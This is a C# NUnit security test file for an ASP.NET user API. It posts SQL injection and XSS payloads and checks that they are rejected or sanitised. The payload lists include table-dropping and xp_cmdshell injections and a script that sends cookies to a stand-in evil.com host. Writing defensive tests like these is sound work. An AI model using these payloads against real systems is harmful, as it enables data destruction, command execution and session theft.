using NUnit.Framework;
using SafeVault.Services;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.Extensions.DependencyInjection;
using SafeVault.Data;
using Microsoft.EntityFrameworkCore;
using System.Net.Http;
using System.Text;
using System.Text.Json;
using SafeVault.Models;

namespace SafeVault.Tests
{
    [TestFixture]
    public class SecurityTests
    {
        private WebApplicationFactory<Program> _factory;
        private HttpClient _client;
        private SafeVaultContext _context;

        [SetUp]
        public void Setup()
        {
            _factory = new WebApplicationFactory<Program>()
                .WithWebHostBuilder(builder =>
                {
                    builder.ConfigureServices(services =>
                    {
                        // Remove all existing DbContext registrations
                        var descriptors = services.Where(d => d.ServiceType == typeof(DbContextOptions<SafeVaultContext>) || 
                                                           d.ServiceType == typeof(SafeVaultContext)).ToList();
                        foreach (var descriptor in descriptors)
                        {
                            services.Remove(descriptor);
                        }

                        // Add only InMemory database for testing
                        services.AddDbContext<SafeVaultContext>(options =>
                        {
                            options.UseInMemoryDatabase("TestDatabase");
                        });
                    });
                });

            _client = _factory.CreateClient();
            
            using (var scope = _factory.Services.CreateScope())
            {
                _context = scope.ServiceProvider.GetRequiredService<SafeVaultContext>();
                _context.Database.EnsureCreated();
            }
        }

        [TearDown]
        public void TearDown()
        {
            _client?.Dispose();
            _factory?.Dispose();
        }

        [Test]
        public void TestForSQLInjection_UsernameField()
        {
            // Test SQL injection attempts in username field
            var sqlInjectionPayloads = new[]
            {
                "admin'; DROP TABLE Users; --",
                "admin' OR '1'='1",
                "admin' UNION SELECT * FROM Users --",
                "admin'; INSERT INTO Users (Username, Email) VALUES ('hacker', 'hack@evil.com'); --",
                "admin' OR 1=1 --",
                "admin'; EXEC xp_cmdshell('dir'); --"
            };

            foreach (var payload in sqlInjectionPayloads)
            {
                var request = new
                {
                    Username = payload,
                    Email = "test@example.com"
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with SQL injection
                Assert.That(response.StatusCode, Is.Not.EqualTo(System.Net.HttpStatusCode.Created), 
                    $"SQL injection payload '{payload}' should not create a user");
            }
        }

        [Test]
        public void TestForSQLInjection_EmailField()
        {
            // Test SQL injection attempts in email field
            var sqlInjectionPayloads = new[]
            {
                "test@example.com'; DROP TABLE Users; --",
                "test@example.com' OR '1'='1",
                "test@example.com' UNION SELECT * FROM Users --",
                "test@example.com'; INSERT INTO Users (Username, Email) VALUES ('hacker', 'hack@evil.com'); --"
            };

            foreach (var payload in sqlInjectionPayloads)
            {
                var request = new
                {
                    Username = "testuser",
                    Email = payload
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with SQL injection
                Assert.That(response.StatusCode, Is.Not.EqualTo(System.Net.HttpStatusCode.Created), 
                    $"SQL injection payload '{payload}' should not create a user");
            }
        }

        [Test]
        public void TestForXSS_UsernameField()
        {
            // Test XSS attempts in username field
            var xssPayloads = new[]
            {
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src='javascript:alert(\"XSS\")'></iframe>",
                "<svg onload=alert('XSS')>",
                "<input onfocus=alert('XSS') autofocus>",
                "<body onload=alert('XSS')>",
                "<script>document.location='http://evil.com/steal.php?cookie='+document.cookie</script>"
            };

            foreach (var payload in xssPayloads)
            {
                var request = new
                {
                    Username = payload,
                    Email = "test@example.com"
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with XSS payload
                Assert.That(response.StatusCode, Is.Not.EqualTo(System.Net.HttpStatusCode.Created), 
                    $"XSS payload '{payload}' should not create a user");
            }
        }

        [Test]
        public void TestForXSS_EmailField()
        {
            // Test XSS attempts in email field
            var xssPayloads = new[]
            {
                "test@example.com<script>alert('XSS')</script>",
                "test@example.com<img src=x onerror=alert('XSS')>",
                "javascript:alert('XSS')@example.com",
                "test@example.com<iframe src='javascript:alert(\"XSS\")'></iframe>"
            };

            foreach (var payload in xssPayloads)
            {
                var request = new
                {
                    Username = "testuser",
                    Email = payload
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with XSS payload
                Assert.That(response.StatusCode, Is.Not.EqualTo(System.Net.HttpStatusCode.Created), 
                    $"XSS payload '{payload}' should not create a user");
            }
        }

        [Test]
        public void TestInputValidationService_SQLInjectionPrevention()
        {
            
            var maliciousInputs = new[]
            {
                "admin'; DROP TABLE Users; --",
                "admin' OR '1'='1",
                "admin' UNION SELECT * FROM Users --",
                "admin'; INSERT INTO Users VALUES ('hacker', 'hack@evil.com'); --"
            };

            foreach (var input in maliciousInputs)
            {
                var sanitized = InputValidationService.SanitizeForSql(input);
                
                // Should remove dangerous SQL characters
                Assert.That(sanitized, Does.Not.Contain("'"), "Should remove single quotes");
                Assert.That(sanitized, Does.Not.Contain(";"), "Should remove semicolons");
                Assert.That(sanitized, Does.Not.Contain("--"), "Should remove comment markers");
                Assert.That(sanitized, Does.Not.Contain("drop"), "Should remove DROP keyword");
                Assert.That(sanitized, Does.Not.Contain("insert"), "Should remove INSERT keyword");
                Assert.That(sanitized, Does.Not.Contain("union"), "Should remove UNION keyword");
            }
        }

        [Test]
        public void TestInputValidationService_XSSPrevention()
        {
            
            var maliciousInputs = new[]
            {
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src='javascript:alert(\"XSS\")'></iframe>",
                "<svg onload=alert('XSS')>"
            };

            foreach (var input in maliciousInputs)
            {
                var sanitized = InputValidationService.SanitizeForXss(input);
                
                // Should remove dangerous HTML/JavaScript
                Assert.That(sanitized, Does.Not.Contain("<script>"), "Should remove script tags");
                Assert.That(sanitized, Does.Not.Contain("javascript:"), "Should remove javascript protocols");
                Assert.That(sanitized, Does.Not.Contain("onerror="), "Should remove event handlers");
                Assert.That(sanitized, Does.Not.Contain("<iframe>"), "Should remove iframe tags");
                Assert.That(sanitized, Does.Not.Contain("onload="), "Should remove onload handlers");
            }
        }

        [Test]
        public void TestInputValidationService_EmailValidation()
        {
            
            var validEmails = new[]
            {
                "user@example.com",
                "test.email@domain.co.uk",
                "user+tag@example.org"
            };

            var invalidEmails = new[]
            {
                "invalid-email",
                "@example.com",
                "user@",
                "user@.com",
                "user..name@example.com"
            };

            foreach (var email in validEmails)
            {
                Assert.That(InputValidationService.IsValidEmail(email), Is.True, 
                    $"Email '{email}' should be valid");
            }

            foreach (var email in invalidEmails)
            {
                Assert.That(InputValidationService.IsValidEmail(email), Is.False, 
                    $"Email '{email}' should be invalid");
            }
        }

        [Test]
        public void TestInputValidationService_UsernameValidation()
        {
            
            var validUsernames = new[]
            {
                "user123",
                "test_user",
                "user-name",
                "User123"
            };

            var invalidUsernames = new[]
            {
                "ab", // Too short
                "user@domain", // Invalid characters
                "user name", // Spaces not allowed
                "user<script>", // HTML tags not allowed
                "" // Empty not allowed
            };

            foreach (var username in validUsernames)
            {
                Assert.That(InputValidationService.IsValidUsername(username), Is.True, 
                    $"Username '{username}' should be valid");
            }

            foreach (var username in invalidUsernames)
            {
                Assert.That(InputValidationService.IsValidUsername(username), Is.False, 
                    $"Username '{username}' should be invalid");
            }
        }

        [Test]
        public void TestSecureUserService_ParameterizedQueries()
        {
            using (var scope = _factory.Services.CreateScope())
            {
                var context = scope.ServiceProvider.GetRequiredService<SafeVaultContext>();
                var validationService = new InputValidationService();
                var userService = new SecureUserService(context, validationService);

                // Test that malicious input doesn't affect database
                var maliciousUsername = "admin'; DROP TABLE Users; --";
                var result = userService.CreateUserAsync(maliciousUsername, "test@example.com").Result;
                
                // Should not create user with malicious input
                Assert.That(result, Is.Null, "Should not create user with malicious username");
                
                // Verify table still exists and is accessible
                var userCount = context.Users.Count();
                Assert.That(userCount, Is.GreaterThanOrEqualTo(0), "Database should still be accessible");
            }
        }

        [Test]
        public void TestSecurityHeaders()
        {
            var response = _client.GetAsync("/api/users").Result;
            
            // Check for security headers
            Assert.That(response.Headers.Contains("X-Content-Type-Options"), Is.True, 
                "Should include X-Content-Type-Options header");
            Assert.That(response.Headers.Contains("X-Frame-Options"), Is.True, 
                "Should include X-Frame-Options header");
            Assert.That(response.Headers.Contains("X-XSS-Protection"), Is.True, 
                "Should include X-XSS-Protection header");
        }

        [Test]
        public void TestPaginationSecurity()
        {
            // Test that pagination parameters are properly validated
            var response = _client.GetAsync("/api/users?pageNumber=-1&pageSize=1000").Result;
            
            Assert.That(response.IsSuccessStatusCode, Is.True, 
                "Should handle invalid pagination parameters gracefully");
        }
    }
}
